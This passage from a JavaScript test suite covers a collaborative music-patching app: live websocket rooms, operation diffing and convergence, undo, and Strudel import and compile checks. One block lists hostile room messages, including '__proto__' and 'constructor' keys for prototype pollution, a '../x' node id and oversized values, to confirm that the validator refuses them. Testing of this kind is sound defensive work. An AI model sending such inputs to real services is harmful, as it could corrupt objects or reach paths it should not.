      const tick = () => new Promise((r) => setTimeout(r, 0)), settleAll = async () => { for (let i = 0; i < 8; i++) await tick(); };
      const board = () => { const g = G.emptyGraph(); const a = G.makeNode('melody', 0, 0, {}); a.id = 'm'; const b = G.makeNode('synth', 300, 0, {}); b.id = 's'; const o = G.makeNode('output', 600, 0, {}); o.id = 'o'; g.nodes.push(a, b, o); g.wires.push({ id: 'w0', from: { node: 'm', port: 'out' }, to: { node: 's', port: 'in' } }); return g; };
      const auth = { authorize: async (c) => (c && c.value === 'M' ? { principal: 'm', role: 'owner' } : c && c.value === 'E' ? { principal: 'e', role: 'editor' } : c && c.value === 'W' ? { principal: 'w', role: 'viewer' } : { refused: 'that link is not valid' }), rotate: async () => ({ edit: 'E2', watch: 'W2' }) };
      const room = createRoom({ graph: board(), auth, facts: {} });
      const timers = []; const wait = (f) => { timers.push(f); return timers.length; };
      const sockets = [];
      const makeSocket = (url) => { const ws = { readyState: 0, onopen: null, onmessage: null, onclose: null, onerror: null, url };
        const c = { meta: {}, send: (t) => setTimeout(() => ws.onmessage && ws.readyState === 1 && !ws.swallow && ws.onmessage({ data: t }), 0), close: () => setTimeout(() => { if (ws.readyState === 1) { ws.readyState = 3; ws.onclose && ws.onclose({}); } }, 3) };   // a real socket delivers what was sent before it closes
        ws.send = (t) => { (ws.sent ||= []).push(t); if (ws.readyState === 1) setTimeout(() => room.message(c, t), 0); };
        ws.close = () => { if (ws.readyState === 3) return; ws.readyState = 3; room.closed(c); setTimeout(() => ws.onclose && ws.onclose({}), 0); };
        ws.drop = () => { ws.readyState = 3; room.closed(c); setTimeout(() => ws.onclose && ws.onclose({}), 0); };   // the line fell away: no word from the server
        room.open(c); setTimeout(() => { ws.readyState = 1; ws.onopen && ws.onopen({}); }, 0); sockets.push(ws); return ws; };
      const join = (name, cred, mine) => { const told = [], ev = { closed: null, reset: null, state: [] };
        const store = createStore(mine ? board() : G.emptyGraph()), peers = P.createPeers();
        const sock = createRoomSocket({ url: 'ws://x/api/room/r', credential: cred, name, makeSocket, wait, onState: (s) => ev.state.push(s), onReset: (l) => { ev.reset = l; }, onClosed: (w) => { ev.closed = w; },
          onWelcome: ({ role }) => rs.setRole(role) });
        const cursors = P.createPeers();   // the people list is what the UI draws from; here it stands in for startCursors
        sock.presence.onmessage((m) => { if (m.t === 'hello') peers.join(m.from, m.name, m.role); else if (m.t === 'bye') peers.leave(m.from); else if (m.t === 'move') peers.move(m.from, m.p); });
        const rs = startRoomSync({ store, transport: sock.transport, me: sock.me, peers, host: false, own: !!mine, role: 'edit', notify: (t) => told.push(t) });
        return { store, sock, rs, told, ev, peers }; };
      const M = join('Mia', 'M', true), E = join('Eli', 'E', false), W = join('Wes', 'W', false), X = join('Eve', 'bad', false);
      await settleAll();
      const ids = (c) => c.store.graph.nodes.map((n) => n.id).sort().join(',');
      check('Live room: a maker, an editor and a watcher each get the board and a live connection; a wrong link is closed with a plain reason', M.sock.state === 'live' && ids(E) === 'm,o,s' && ids(W) === 'm,o,s' && W.sock.role === 'watch' && X.ev.closed === 'that link is not valid' && X.sock.state === 'closed');
      check('Live room: each person sees the others by name and role (from the server\'s people list)', M.peers.all().map((p) => p.name + ':' + p.role).sort().join() === 'Eli:edit,Wes:watch' && W.peers.all().length === 2);
      E.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 77; }); await settleAll();
      check('Live room: an editor\'s change reaches the maker and the watcher through the server, and is acknowledged', M.store.graph.nodes.find((n) => n.id === 'm').x === 77 && W.store.graph.nodes.find((n) => n.id === 'm').x === 77 && E.rs.pending === 0 && E.rs.rev === 1 && M.rs.rev === 1);
      const wb = ids(W); W.store.update((g) => { g.nodes = []; }); await settleAll();
      check('Live room: the watcher cannot change the board, is told once, and nobody else sees anything', ids(W) === wb && ids(M) === wb && W.told.length === 1 && room.rev === 1);
      M.store.update((g) => { g.nodes.find((n) => n.id === 's').x = 333; }); await settleAll();
      E.store.update((g) => { g.nodes.find((n) => n.id === 'o').x = 640; }); await settleAll();
      E.rs.undo(); await settleAll();
      check('Live room: undo takes back only the person\'s own change and leaves what the maker did', E.store.graph.nodes.find((n) => n.id === 'o').x === 600 && E.store.graph.nodes.find((n) => n.id === 's').x === 333 && M.store.graph.nodes.find((n) => n.id === 'o').x === 600 && M.store.graph.nodes.find((n) => n.id === 's').x === 333);
      // the line drops: the editor keeps working, and the change goes out on return
      sockets[1].drop(); await settleAll();
      check('Live room: when the line drops the pill says reconnecting, the others see the person leave, and the board still works', E.sock.state === 'reconnecting' && M.peers.all().length === 1 && E.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 99; }) !== undefined && E.rs.pending === 1);
      M.store.update((g) => { g.nodes.find((n) => n.id === 's').x = 444; }); await settleAll();
      timers.splice(0).forEach((f) => f()); await settleAll();
      check('Live room: on return the editor gets the whole board, sends the change made offline, and both sides end on the same board', E.sock.state === 'live' && E.rs.pending === 0 && E.store.graph.nodes.find((n) => n.id === 'm').x === 99 && E.store.graph.nodes.find((n) => n.id === 's').x === 444 && M.store.graph.nodes.find((n) => n.id === 'm').x === 99 && ids(E) === ids(M) && M.peers.all().length === 2);
      // D80 F2: the server applied a change but its answer was lost with the line; somebody else changed the same thing after; the resend must not bring the old value back
      { const ews = sockets[sockets.length - 1], nx = (c) => c.store.graph.nodes.find((n) => n.id === 'm').x;
        ews.swallow = true; E.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 777; }); await settleAll();
        M.store.update((g) => { g.nodes.find((n) => n.id === 'm').x = 888; }); await settleAll();   // while E's answer is lost
        ews.drop(); await settleAll(); timers.splice(0).forEach((f) => f()); await settleAll();
        check('Live room (D80 F2): a change whose answer was lost does not overwrite what somebody did after it: every board ends on the newer value, nothing is left pending', nx(M) === 888 && nx(E) === 888 && nx(W) === 888 && E.rs.pending === 0 && E.sock.state === 'live'); }
        { const hello = JSON.parse(sockets[sockets.length - 1].sent.find((t) => /"hello"/.test(t)) || '{}'); check('Live room (0022 F1): the reconnecting page says in its hello the highest change number it has sent, so a server that forgot the tab still refuses the old ones', hello.t === 'hello' && Number.isSafeInteger(hello.seq) && hello.seq >= 1 && /^u[a-z0-9]+$/.test(hello.tab), JSON.stringify({ seq: hello.seq, tab: hello.tab })); }
      // the maker resets the links: everyone else is closed, the maker comes straight back
      M.sock.raw({ t: 'reset' }); await settleAll(); timers.splice(0).forEach((f) => f()); await settleAll();
      check('Live room: after a reset the maker has the new links and is back in; the editor and the watcher are closed with the reason', M.ev.reset && M.ev.reset.edit === 'E2' && M.sock.state === 'live' && /links were reset/.test(E.ev.closed) && /links were reset/.test(W.ev.closed));
      // a room that is not there: the socket opens and closes; the client gives up after a few tries and says so
      const gone = { closes: 0 }; const gsock = createRoomSocket({ url: 'ws://x/api/room/none', credential: 'E', name: 'Lost', makeSocket: (u) => { const ws = { readyState: 0, send() {}, close() {} }; setTimeout(() => { ws.readyState = 3; gone.closes++; ws.onclose && ws.onclose({}); }, 0); return ws; }, wait, onClosed: (w) => { gone.why = w; } });
      for (let i = 0; i < 6; i++) { await settleAll(); timers.splice(0).forEach((f) => f()); }
      check('Live room: a room that is gone gives up after three tries with plain words, never "reconnecting" forever', gone.closes === 3 && /closed, or the link was reset/.test(gone.why || '') && gsock.state === 'closed' && !gsock.everIn);
      M.sock.close(); E.sock.close(); W.sock.close();
    }
    // Rooms (G2), phase 0: the pure operations a shared board is built from (docs/design-rooms.md). Diff then apply gives the same board, hostile messages are refused, three simulated clients with optimistic replay always end on the server's board, and undo is per person.
    { const R = await import('../src/roomops.js'), { MODULES: MOD } = await import('../src/modules.js'), { flipSource } = await import('../src/sourceswitch.js'), { normalize: norm, clone: cl, makeNode: mk, uid } = await import('../src/graph.js');
      let seed = 12345; const rnd = () => ((seed = (seed * 1664525 + 1013904223) >>> 0) / 4294967296), pick = (a) => a[Math.floor(rnd() * a.length)];
      const canon = (v) => JSON.stringify(v, (k, x) => (x && typeof x === 'object' && !Array.isArray(x) ? Object.fromEntries(Object.keys(x).filter((q) => x[q] !== undefined).sort().map((q) => [q, x[q]])) : x));
      const TYPES = ['sample', 'samplesource', 'fast', 'slow', 'mask', 'reverb', 'delay', 'filter', 'synth', 'melody', 'rhythm', 'chords', 'slice', 'chop', 'every', 'transpose'].filter((t) => MOD[t]);
      // one random edit, made the way store.update makes one: on a copy, then normalize
      const edit = (g0) => {
        const g = cl(g0), n = g.nodes.length ? pick(g.nodes) : null, kind = Math.floor(rnd() * 11);
        if (kind === 0 && n) { const specs = (MOD[n.type].params || []).filter((q) => q.kind === 'knob'); if (specs.length) { const q = pick(specs); n.params[q.key] = Math.round((q.min + rnd() * (q.max - q.min)) * 1000) / 1000; } }
        else if (kind === 1 && n) { n.x += Math.round(rnd() * 100) - 50; n.y += Math.round(rnd() * 100) - 50; }
        else if (kind === 2 && n) { if (rnd() < 0.5) n.muted = true; else delete n.muted; }
        else if (kind === 3) { const t = pick(TYPES), m = mk(t, Math.round(rnd() * 800), Math.round(rnd() * 600)); g.nodes.push(m); }
        else if (kind === 4 && n && n.type !== 'output' && g.nodes.length > 2) { g.nodes = g.nodes.filter((x) => x.id !== n.id); g.wires = g.wires.filter((w) => w.from.node !== n.id && w.to.node !== n.id); }
        else if (kind === 5 && g.nodes.length > 1) { const a = pick(g.nodes), b = pick(g.nodes); const ins = (MOD[b.type].inputs || []); if (a !== b && ins.length) g.wires.push({ id: uid('w'), from: { node: a.id, port: 'out' }, to: { node: b.id, port: pick(ins).id } }); }
        else if (kind === 6 && g.wires.length) { const w = pick(g.wires); g.wires = g.wires.filter((x) => x.id !== w.id); }
        else if (kind === 7 && n && (n.type === 'sample' || n.type === 'samplesource')) flipSource(n, n.type === 'sample' ? 'file' : 'bank', 'github:o/r@main/k.wav');
        else if (kind === 8 && n && n.type === 'melody') { n.params.steps = pick([4, 8, 12, 16]); }
        else if (kind === 9 && g.nodes.length > 3) { const ids = g.nodes.slice(0, 3).map((x) => x.id); g.groups = rnd() < 0.5 ? [{ id: 'g1', name: 'Group', nodes: ids, collapsed: false }] : []; if (!g.groups.length) delete g.groups; }
        else if (n) { n.collapsed = !n.collapsed || undefined; if (n.collapsed === undefined) delete n.collapsed; }
        norm(g); return g;
      };
      const lessons = LESSONS.map((l) => l.graph()), boards = [...lessons.slice(0, 12), lessons[lessons.length - 1]];
      let roundOk = 0, roundN = 0, firstBad = null;
      for (const base of boards) { let g = cl(base); norm(g); for (let i = 0; i < 25; i++) { const next = edit(g), ops = R.diffGraph(g, next), back = R.applyOps(g, ops).graph; roundN++; if (canon(back) === canon(next)) roundOk++; else if (!firstBad) firstBad = { i, ops: ops.map((o) => o.op) }; g = next; } }
      check(`diff then apply gives the same board: ${roundOk} of ${roundN} random edits on ${boards.length} real boards (parameters, moves, mute, new and removed modules, cables, the Bank/GitHub file switch, step counts, groups, collapse)` + (firstBad ? ' ' + JSON.stringify(firstBad) : ''), roundOk === roundN && roundN > 300);
      const bad = [[], null, 'x', [{}], [{ op: 'nope' }], [{ op: 'setParam', id: 'a', key: '__proto__', value: 1 }], [{ op: 'setParam', id: 'a', key: 'constructor', value: 1 }], [{ op: 'setParam', id: 'a b', key: 'x', value: 1 }], [{ op: 'setParam', id: 'a', key: 'x' }], [{ op: 'setField', id: 'a', key: 'id', value: 'z' }], [{ op: 'setField', id: 'a', key: 'params', value: {} }],
        [{ op: 'addNode', node: { id: 'a', type: 'nonsense' } }], [{ op: 'addNode', node: { id: '../x', type: 'sample' } }], [{ op: 'addNode', node: { id: 'a', type: 'sample', params: { name: 'x'.repeat(300000) } } }], [{ op: 'addWire', wire: { id: 'w', from: { node: 'a', port: 'out' }, to: { node: 'b', port: 'p'.repeat(60) } } }], [{ op: 'setGroups', groups: 'all' }],
        Array.from({ length: 501 }, () => ({ op: 'removeNode', id: 'a' })), [{ op: 'removeNode', id: 5 }]];
      const refused = bad.filter((o) => R.checkOps(o) !== null).length, polluted = (() => { try { R.applyOps({ v: 1, nodes: [{ id: 'a', type: 'sample', x: 0, y: 0, params: {} }], wires: [] }, [{ op: 'setParam', id: 'a', key: '__proto__', value: { polluted: 1 } }]); } catch { /* refused later */ } return ({}).polluted === undefined; })();
      check(`hostile messages are refused before anything is applied (${refused} of ${bad.length}: not a list, unknown kinds, __proto__ and constructor keys, bad ids, a field a module does not have, an unknown module type, a 300 KB value, a long port name, 501 changes) and no object is polluted`, refused === bad.length && polluted);
      // three clients, one server, random order of delivery (each channel keeps its order), refused messages included
      let converged = 0, runs = 12, detail = null;
      for (let run = 0; run < runs; run++) {
        const start = cl(boards[run % boards.length]); norm(start);
        const server = R.createRoomCore(start), clients = [0, 1, 2].map(() => ({ sync: R.createSync(server.graph), inbox: [], out: [] }));
        let accepted = 0;
        const deliverServer = (c) => { const m = c.out.shift(); const r = server.receive(m.ops); if (!r.ok) { c.inbox.push({ t: 'reject', opId: m.opId }); return; } if (r.applied.length) accepted++; clients.forEach((o) => o.inbox.push(o === c ? { t: 'ack', opId: m.opId, applied: r.applied } : { t: 'remote', applied: r.applied })); };
        const deliverClient = (c) => { const m = c.inbox.shift(); if (m.t === 'ack') c.sync.ack(m.opId, m.applied); else if (m.t === 'remote') c.sync.remote(m.applied); else c.sync.reject(m.opId); };
        for (let step = 0; step < 70; step++) {
          const r = rnd(), c = pick(clients);
          if (r < 0.4) { const before = c.sync.view(), after = edit(before), ops = R.diffGraph(before, after); if (ops.length) { const opId = uid('o'); c.sync.local(opId, ops); c.out.push({ opId, ops }); } }
          else if (r < 0.7) { const q = clients.filter((x) => x.out.length); if (q.length) deliverServer(pick(q)); }
          else { const q = clients.filter((x) => x.inbox.length); if (q.length) deliverClient(pick(q)); }
        }
        for (let guard = 0; guard < 2000 && clients.some((c) => c.out.length || c.inbox.length); guard++) { const q = clients.filter((x) => x.out.length); if (q.length && rnd() < 0.5) deliverServer(pick(q)); else { const w = clients.filter((x) => x.inbox.length); if (w.length) deliverClient(pick(w)); } }
        const sg = canon(server.graph), allSame = clients.every((c) => canon(c.sync.view()) === sg && c.sync.pending.length === 0), stable = canon(R.settle(server.graph)) === sg;
        if (allSame && stable && server.rev === accepted) converged++; else if (!detail) detail = { run, allSame, stable, rev: server.rev, accepted, pending: clients.map((c) => c.sync.pending.length) };
      }
      check(`three clients and a server (random edits, random delivery, optimistic replay) end on one board in ${converged} of ${runs} runs, the board is exactly what the app would keep, and every accepted change moved the revision by one` + (detail ? ' ' + JSON.stringify(detail) : ''), converged === runs);
      // undo, per person
      const mkBoard = () => { const g = eg(), a = mn('sample', 0, 0, { name: 'bd' }), f = mn('filter', 100, 0, { cutoff: 1000 }), o = mn('output', 200, 0, {}); g.nodes.push(a, f, o); g.wires.push({ id: 'w1', from: { node: a.id, port: 'out' }, to: { node: f.id, port: 'in' } }, { id: 'w2', from: { node: f.id, port: 'out' }, to: { node: o.id, port: 'in' } }); normalize(g); return { g, a, f, o }; };
      { const { g, a, f } = mkBoard(), after = cl(g); after.nodes.find((n) => n.id === f.id).params.cutoff = 3000; after.nodes.find((n) => n.id === a.id).x = 77;
        const fwd = R.diffGraph(g, after), inv = R.invertOps(fwd, g), back = R.applyOps(after, inv).graph;
        const removed = cl(g); removed.nodes = removed.nodes.filter((n) => n.id !== f.id); removed.wires = [];
        const fwd2 = R.diffGraph(g, removed), back2 = R.applyOps(removed, R.invertOps(fwd2, g)).graph;
        const byId = (x) => canon({ ...x, nodes: [...x.nodes].sort((p, q) => p.id.localeCompare(q.id)), wires: [...x.wires].sort((p, q) => p.id.localeCompare(q.id)) });   // a module that comes back is last in the list; what matters is which ones there are
        check('inverse operations put back exactly what a change overwrote (a setting and a move; and a removed module with both of its cables)', canon(back) === canon(g) && byId(back2) === byId(g)); }
      { const { g, f } = mkBoard(), mine = cl(g); mine.nodes.find((n) => n.id === f.id).params.cutoff = 3000;
        const fwd = R.diffGraph(g, mine), theirs = cl(mine); theirs.nodes.find((n) => n.id === f.id).params.cutoff = 500;
        const u1 = R.guardedInverse(fwd, g, mine), u2 = R.guardedInverse(fwd, g, theirs);
        check('undo leaves out what somebody else changed after you, and says so; with nobody in between it undoes it', u1.ops.length === 1 && u1.skipped.length === 0 && u2.ops.length === 0 && u2.skipped.length === 1 && /changed after you/.test(u2.skipped[0])); }
      { const { g, a, f } = mkBoard(), removedMine = cl(g); removedMine.nodes = removedMine.nodes.filter((n) => n.id !== f.id); removedMine.wires = [];
        const fwd = R.diffGraph(g, removedMine), again = cl(removedMine); again.nodes.push(cl(g.nodes.find((n) => n.id === f.id)));
        const u1 = R.guardedInverse(fwd, g, removedMine), u2 = R.guardedInverse(fwd, g, again), gone = cl(removedMine); gone.nodes = gone.nodes.filter((n) => n.id !== a.id);
        const u3 = R.guardedInverse(fwd, g, gone);
        check('undoing a removed module brings it back with its cables, but not when someone added the same module again, and not a cable whose other end is gone', u1.ops.some((o) => o.op === 'addNode') && u1.ops.filter((o) => o.op === 'addWire').length === 2 && !u2.ops.some((o) => o.op === 'addNode') && !u3.ops.some((o) => o.op === 'addWire' && o.wire.id === 'w1')); }
      const room = R.createRoomCore(mkBoard().g), r1 = room.receive([{ op: 'setParam', id: 'nope', key: 'x', value: 1 }]), r2 = room.receive([{ op: 'bad' }]);
      check('the server core: a change to a module that is gone changes nothing (revision stays 0), a bad message is refused with a reason', r1.ok && r1.applied.length === 0 && room.rev === 0 && !r2.ok && typeof r2.reason === 'string'); }
    // Codex's review of 0016 (F1 to F8): explicit zero stages, the envelope state across the switch, names against the whole board, trim through combiners and bad orders, positions of events, the splice picture, tiny boundary lists
    { const { importStrudel } = await import('../src/importer.js'), { cleanGraph } = await import('../src/validate.js'), { flipSource } = await import('../src/sourceswitch.js'), { sliceCut } = await import('../src/compile.js'), { sampleNameSync } = await import('../src/samplesource.js'), { uid } = await import('../src/graph.js');
      const adsr = (await import('../node_modules/superdough/helpers.mjs')).getADSRValues;
      const eqv = (a, b) => JSON.stringify(a) === JSON.stringify(b);
      // F1: a stage written as 0 is not "none" in Strudel; it becomes the smallest value Strudel reads the same way
      check('Strudel reads decay(0) as decay 0.001 and release(0) as release 0.01 (and not as unset): the values the importer and the old-board migration now use ' + JSON.stringify([adsr([undefined, 0, undefined, undefined]), adsr([undefined, 0.001, undefined, undefined]), adsr([undefined, undefined, undefined, 0]), adsr([undefined, undefined, undefined, 0.01]), adsr([undefined, undefined, undefined, undefined])]),
        eqv(adsr([undefined, 0, undefined, undefined]), adsr([undefined, 0.001, undefined, undefined])) && eqv(adsr([undefined, undefined, undefined, 0]), adsr([undefined, undefined, undefined, 0.01])) && !eqv(adsr([undefined, 0, undefined, undefined]), adsr([undefined, undefined, undefined, undefined])));
      const oldRow = (params) => { const r = cleanGraph({ v: 1, nodes: [{ id: 'a', type: 'sample', x: 0, y: 0, params: { name: 'bd', ...params } }, { id: 'o', type: 'output', x: 0, y: 0, params: {} }], wires: [{ id: 'w', from: { node: 'a', port: 'out' }, to: { node: 'o', port: 'in' } }] }); return compile(r.graph || r).run; };
      const z1 = oldRow({ decay: 0 }), z2 = oldRow({ release: 0 }), z3 = oldRow({ attack: 0 }), z4 = oldRow({});
      check('a saved board with an explicit decay 0 or release 0 still writes a set decay and release (0.001 and 0.01, the same sound), an explicit attack 0 and a board with none write none ' + JSON.stringify([z1, z2, z3, z4].map((c) => (c.match(/\.(attack|decay|release)\([^)]*\)/g) || []).join(''))),
        /\.decay\(0\.001\)/.test(z1) && /\.release\(0\.01\)/.test(z2) && !/attack|decay|release/.test(z3) && !/attack|decay|release/.test(z4));
      const zi = ['$: s("bev").decay(0)', '$: s("bev").release(0)', '$: s("bev").decay(0).release(0)'].map((src) => { const r = importStrudel(src), code = compile(r.graph).code; return { skipped: r.report.skipped.length, calls: (code.match(/\.(decay|release)\([^)]*\)/g) || []).join('') }; });
      check('code with .decay(0) or .release(0) imports and writes .decay(0.001) and .release(0.01), not nothing ' + JSON.stringify(zi), zi[0].calls === '.decay(0.001)' && zi[1].calls === '.release(0.01)' && zi[2].calls === '.decay(0.001).release(0.01)' && zi.every((x) => x.skipped === 0));
      // F2: the envelope switch state travels with the stage values
      const sw = { id: 'n1', type: 'sample', params: { name: 'bd', env: 'on', attack: 0.4, decay: 0.8, release: 0.2 } }; flipSource(sw, 'file', 'github:o/r@main/k.wav'); const toFile = { type: sw.type, env: sw.params.env, a: sw.params.attack }; flipSource(sw, 'bank'); const back = { type: sw.type, env: sw.params.env, d: sw.params.decay };
      const sw2 = { id: 'n2', type: 'sample', params: { name: 'bd', env: 'off', attack: 0.4 } }; flipSource(sw2, 'file', 'github:o/r@main/k.wav'); flipSource(sw2, 'bank');
      check('switching Bank to GitHub file and back keeps the envelope On with its stages, and keeps it Off ' + JSON.stringify([toFile, back, sw2.params.env]), toFile.env === 'on' && toFile.a === 0.4 && back.type === 'sample' && back.env === 'on' && back.d === 0.8 && sw2.params.env === 'off');
      // helpers for boards
      const link = (g, a, b, port = 'in') => g.wires.push({ id: uid('w'), from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
      const events = async (c) => (await evaluate(c, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => [h.value.s, +(h.value.begin ?? -1).toFixed(4), +(h.value.end ?? -1).toFixed(4)]);
      // F3: a Source's readable name against every sound name on the board
      const nb = () => { const g = eg(), o = mn('output', 0, 0, {}); g.nodes.push(o); return { g, o }; };
      { const { g, o } = nb(), src = mn('samplesource', 0, 0, { src: 'github:r/t@main/sine.wav' }), nt = mn('notetext', 0, 60, { text: 'c4' }), sy = mn('synth', 100, 60, { wave: 'sine' }); g.nodes.push(src, nt, sy); link(g, src, o); link(g, nt, sy); link(g, sy, o); normalize(g);
        const c = compile(g), head = c.code.split('\n')[0];
        check('a Source called sine.wav next to a sine synth is named sine_2, so s("sine") still means the synth ' + JSON.stringify(head), /sine_2: \['sine\.wav'\]/.test(head) && /s\("sine_2"\)/.test(c.code) && /sine"\)/.test(c.code.replace('s("sine_2")', '')) && c.run.includes(sampleNameSync('github:r/t@main/sine.wav'))); }
      { const { g, o } = nb(), src = mn('samplesource', 0, 0, { src: 'github:r/t@main/bd.wav' }), dm = mn('drums', 0, 80, {}), cs = mn('codesource', 0, 160, { code: '$: s("hh*2")' }); g.nodes.push(src, dm, cs); link(g, src, o); link(g, dm, o); link(g, cs, o); normalize(g);
        const c = compile(g), head = c.code.split('\n')[0], dword = /s\("([a-z0-9_ ]+)/.exec(c.run);
        check('a Source called bd.wav next to a Drum Machine (bd) and a Strudel Code source (hh) takes neither name ' + JSON.stringify(head), /bd_2: \['bd\.wav'\]/.test(head) && !/\bhh: /.test(head) && !!dword); }
      // F4 and F5: trim through combiners, with untrimmed sources, and an order that cannot be written
      const trimBoard = (join, orderOk = true) => { const { g, o } = nb(), a = mn('sample', 0, 0, { name: 'bd', begin: 0.2, end: 0.8 }), b = mn('sample', 0, 80, { name: 'sd' }), j = mn(join, 100, 40, join === 'fast' ? { n: 1 } : { n: 2 }), sl = mn('slice', 200, 40, { n: 4, order: orderOk ? '0 1 2 3' : 'bad', mode: 'slice' }); g.nodes.push(a, b, j, sl); link(g, a, j, join === 'fast' ? 'in' : 'in1'); link(g, b, j, join === 'fast' ? 'in' : 'in2'); link(g, j, sl); link(g, sl, o); normalize(g); return { g, sl }; };
      for (const join of ['fast', 'stack']) { const { g } = trimBoard(join), c = compile(g), ev = await events(c.run), whole = ev.every(([, b, e]) => [0, 0.25, 0.5, 0.75].includes(b) && [0.25, 0.5, 0.75, 1].includes(e));
        check(`a trimmed and an untrimmed sound through ${join} into slice(4): neither is trimmed (parts are quarters of each whole file), no begin or end is written, and it says why ` + JSON.stringify(ev.slice(0, 4)), ev.length >= 4 && whole && !/\.begin\(|\.end\(/.test(c.code) && c.issues.some((i) => /share one start and end/.test(i.msg))); }
      { const { g, o } = nb(), a = mn('sample', 0, 0, { name: 'bd', begin: 0.2, end: 0.8 }), b = mn('sample', 0, 80, { name: 'sd', begin: 0.2, end: 0.8 }), st = mn('stack', 100, 40, { n: 2 }), sl = mn('slice', 200, 40, { n: 4, order: '0 1 2 3', mode: 'slice' }); g.nodes.push(a, b, st, sl); link(g, a, st, 'in1'); link(g, b, st, 'in2'); link(g, st, sl); link(g, sl, o); normalize(g);
        const c = compile(g), ev = await events(c.run);
        check('two sounds with the same trim through a stack into slice(4): both are cut inside it (0.2 to 0.8), and no begin or end is left in front of the slice ' + JSON.stringify(ev.slice(0, 4)), ev.length >= 4 && ev.every(([, b0, e0]) => b0 >= 0.2 - 1e-6 && e0 <= 0.8 + 1e-6) && !/\.begin\(|\.end\(/.test(c.code) && c.issues.length === 0); }
      { const { g, sl } = trimBoard('fast', false), bad = compile(g); sl.params.order = '0 1 2 3'; const good = compile(g);
        check('a Slice whose order cannot be written passes the sound on exactly as it was, trim included, and a valid order afterwards cuts as before', /\.begin\(0\.2\)/.test(bad.code) && /\.end\(0\.8\)/.test(bad.code) && bad.issues.some((i) => /Slice/.test(i.msg)) && !/\.begin\(/.test(good.code)); }
      const cutOf = (mode, trims) => { const { g, o } = nb(), sl = mn('slice', 300, 0, { n: 4, order: '0 1', mode }); g.nodes.push(sl); trims.forEach((t, i) => { const a = mn('sample', 0, i * 80, { name: 'bd', ...t }); g.nodes.push(a); link(g, a, sl); }); link(g, sl, o); return sliceCut(g, sl); };
      const modes = [cutOf('slice', [{}]).mode, cutOf('slice', [{ begin: 0.2, end: 0.8 }]).mode, cutOf('slice', [{ begin: 0.2, end: 0.8 }, { begin: 0.2, end: 0.8 }]).mode, cutOf('slice', [{ begin: 0.2, end: 0.8 }, {}]).mode, cutOf('splice', [{ begin: 0.2, end: 0.8 }]).mode], ranges = [cutOf('slice', [{ begin: 0.2, end: 0.8 }]).range, cutOf('splice', [{ begin: 0.2, end: 0.8 }]).range];
      check('what a Slice cuts (one decision for the compiler and the picture): plain, bounds, bounds for two equal trims, dropped for a mix, dropped for a splice, with the picture range 0.2-0.8 or 0-1 accordingly ' + JSON.stringify([modes, ranges]), eqv(modes, ['plain', 'bounds', 'bounds', 'dropped', 'dropped']) && eqv(ranges, [[0.2, 0.8], [0, 1]]));
      // F6: event positions are in the code that ran; each segment knows both places
      { const { g, o } = nb(), f = mn('samplesource', 0, 0, { src: 'github:o/r@main/tone.wav' }), hh = mn('sample', 0, 80, { name: 'hh*2' }); g.nodes.push(f, hh); link(g, f, o); link(g, hh, o); normalize(g);
        const c = compile(g), seg = c.segments.find((q) => q.node === hh.id && q.role === 'mini'), fseg = c.segments.find((q) => q.node === f.id && q.role === 'mini');
        const locs = []; for (const h of (await evaluate(c.run, false)).queryArc(0, 1).filter((q) => q.hasOnset())) for (const l of h.context.locations || []) locs.push({ s: h.value.s, ...l });
        const hit = (l) => c.segments.filter((q) => l.start >= q.rfrom && l.end <= q.rto && q.role === 'mini').map((q) => q.node), hhLocs = locs.filter((l) => l.s === 'hh');
        check('each segment has its place in the text shown and in the code that ran, the code that ran has the same words at those places, and every playing event position falls inside the right module\'s segment ' + JSON.stringify({ code: [seg.from, seg.to], run: [seg.rfrom, seg.rto] }),
          c.code.slice(seg.from, seg.to) === c.run.slice(seg.rfrom, seg.rto) && c.run.slice(fseg.rfrom, fseg.rto).startsWith('"pbsrc_') && seg.rfrom !== seg.from && hhLocs.length >= 2 && hhLocs.every((l) => hit(l).includes(hh.id)) && locs.filter((l) => l.s !== 'hh').every((l) => hit(l).includes(f.id))); }
      // F8: a boundary list is read back only when it is exactly the one the compiler writes
      const tiny = importStrudel('$: s("bd").slice([0.5, 0.50001, 0.50004], "0 1")'), nice = importStrudel('$: s("bd").slice([0, 0.25, 0.5, 0.75, 1], "0 1")'), under = importStrudel('$: s("bd").slice([0.2, 0.35, 0.5, 0.65, 0.8], "0 1")');
      check('a boundary list with tiny unequal parts is read back as exact cuts (the boundaries are kept as written, so the parts are not made equal), and equal parts as the compiler writes them are read back as before ' + JSON.stringify([tiny.graph.nodes.some((n) => n.type === 'slice'), nice.graph.nodes.some((n) => n.type === 'slice'), under.graph.nodes.some((n) => n.type === 'slice')]), tiny.graph.nodes.find((n) => n.type === 'slice')?.params.cuts === '0.50001' && !nice.graph.nodes.find((n) => n.type === 'slice')?.params.cuts && under.graph.nodes.some((n) => n.type === 'slice'));
      // dragged cuts: the boundary list the person made plays exactly the same events when imported and written again (real Strudel, 8 cycles)
      const lines = ['$: s("bev").slice([0, 0.1, 0.35, 0.6, 1], "0 2 1 3")', '$: s("bev").slice([0.2, 0.3, 0.9], "0 1 1 0")', '$: s("bev").slice([0.5, 0.50001, 0.50004], "0 1")', '$: s("bev*2").slice([0, 0.05, 0.1, 0.4, 0.45, 0.8, 0.95, 1], "<0 3> 5 [1 7] 2")', '$: s("bev").slice([0.25, 0.4, 0.55, 0.75], "{0 2 1}%4")'], rows2 = [];
      for (const src of lines) { const r = importStrudel(src), code = compile(r.graph).code, a = await evs(src, 8), b = await evs(code, 8); rows2.push({ ok: r.graph.nodes.some((n) => n.type === 'slice'), skipped: r.report.skipped.length, same: JSON.stringify(a) === JSON.stringify(b) && a.length > 0, listBack: code.includes(src.slice(src.indexOf('[') , src.indexOf(']') + 1)) || /\.slice\(\[/.test(code) }); }
      check('Slice cuts: lists with unequal parts (4 parts, 2 parts inside a trim, tiny parts, 7 parts, a polymeter order) become a Slice with cuts and play the same events over 8 cycles ' + JSON.stringify(rows2.map((x) => [x.ok, x.same])), rows2.every((x) => x.ok && x.same && x.skipped === 0 && x.listBack)); }
    // Melody Sequencer: a new one keeps a steady pace, so going from 4 to 8 to 16 steps lengthens the loop and never speeds the steps up
